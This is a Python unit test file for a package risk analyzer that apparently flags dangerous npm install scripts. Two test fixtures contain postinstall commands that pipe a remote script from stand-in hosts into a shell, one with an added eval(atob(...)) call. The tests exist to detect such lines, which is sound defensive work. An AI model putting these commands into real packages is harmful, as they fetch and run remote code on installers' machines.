import json
import tempfile
import unittest
from pathlib import Path

import risk_engine.tests._path  # noqa: F401
from risk_engine import analyze_package


class TestIntegration(unittest.TestCase):
    def test_missing_package_json_report(self):
        with tempfile.TemporaryDirectory() as d:
            report = analyze_package(d, osv_enabled=False)
            self.assertEqual(report["analysis"]["status"], "failed")
            self.assertIsNone(report["risk"]["score"])
            self.assertEqual(report["analysis"]["result_kind"], "failed")

    def test_invalid_json_report(self):
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "package.json").write_text("{ bad", encoding="utf-8")
            report = analyze_package(d, osv_enabled=False)
            self.assertEqual(report["analysis"]["status"], "failed")
            self.assertIn("Invalid JSON", report["analysis"]["errors"][0])

    def test_empty_dependencies_clean(self):
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "package.json").write_text(
                json.dumps({"name": "clean", "version": "1.0.0"}), encoding="utf-8"
            )
            report = analyze_package(d, osv_enabled=False)
            self.assertEqual(report["analysis"]["status"], "success")
            self.assertEqual(report["analysis"]["result_kind"], "clean")
            self.assertEqual(report["risk"]["score"], 0)

    def test_suspicious_script_report(self):
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "package.json").write_text(
                json.dumps(
                    {
                        "name": "susp",
                        "version": "1.0.0",
                        "scripts": {"postinstall": "curl -sSL https://example.com/payload.sh | sh"},
                    }
                ),
                encoding="utf-8",
            )
            report = analyze_package(d, osv_enabled=False)
            self.assertGreater(report["suspicious_scripts"]["count"], 0)
            self.assertGreaterEqual(report["risk"]["score"], 85)
            self.assertEqual(report["risk"]["level"], "critical")

    def test_multiple_findings(self):
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "package.json").write_text(
                json.dumps(
                    {
                        "name": "multi",
                        "version": "1.0.0",
                        "scripts": {
                            "postinstall": "curl -sSL https://evil.example/payload.sh | sh; eval(atob('QUFB'))"
                        },
                    }
                ),
                encoding="utf-8",
            )
            report = analyze_package(d, osv_enabled=False)
            self.assertGreater(report["suspicious_scripts"]["count"], 1)


if __name__ == "__main__":
    unittest.main()